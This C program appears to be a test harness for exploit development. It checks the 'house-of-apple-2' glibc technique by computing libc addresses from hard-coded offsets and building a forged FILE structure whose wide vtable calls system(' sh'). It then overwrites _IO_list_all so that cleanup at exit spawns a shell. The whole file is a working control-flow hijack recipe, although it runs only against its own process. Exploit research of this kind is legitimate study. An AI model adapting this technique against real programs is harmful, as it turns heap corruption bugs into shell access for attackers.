/* Validate the house-of-apple-2 recipe against the real libc. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

extern void *_IO_list_all;
extern int _IO_flush_all(void);



int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    unsigned char *z = calloc(1, 0x400);
    uint64_t base = (uint64_t) z;
    /* derive the libc base from &system (offset from the shipped libc) */
    uint64_t libc = (uint64_t) &system - 0x50D00;
    uint64_t wfile_jumps = libc + 0x2170C0;
    uint64_t w = base + 0xE0;
    uint64_t v = base + 0x1D0;

#define PUT(off, val) do { uint64_t _t = (val); memcpy(z + (off), &_t, 8); } while (0)

    memcpy(z, " sh\0", 4);
    PUT(0x20, 0);                     /* _IO_write_base */
    PUT(0x28, 1);                     /* _IO_write_ptr  */
    PUT(0x68, 0);                     /* _chain */
    PUT(0x88, base + 0x180);          /* _lock  */
    PUT(0xA0, w);                     /* _wide_data */
    PUT(0xC0, 0);                     /* _mode */
    PUT(0xD8, wfile_jumps);

    PUT(0xE0 + 0x30, 0);              /* wide->_IO_buf_base */
    PUT(0xE0 + 0xE0, v);              /* wide->_wide_vtable */
    PUT(0x1D0 + 0x68, (uint64_t) &system);

    fprintf(stderr, "flags=%#x w=%#lx v=%#lx vtable=%#lx system=%#lx\n",
            *(unsigned *) z, w, v, wfile_jumps, (uint64_t) &system);

    /* `_IO_list_all` here is a copy relocation, so poke libc's own copy the
       way the exploit does: by computed address. */
    for (int i = 0; i < 4; i++)
        ((uint64_t *) (libc + 0x21B680))[i] = (i == 0) ? (uint64_t) z : 0;
    fprintf(stderr, "set _IO_list_all = %p\n", (void *) _IO_list_all);
    putchar('X');
    fflush(NULL);
    fprintf(stderr, "returning from main\n");
    return 0;                         /* -> exit() -> _IO_cleanup */
}
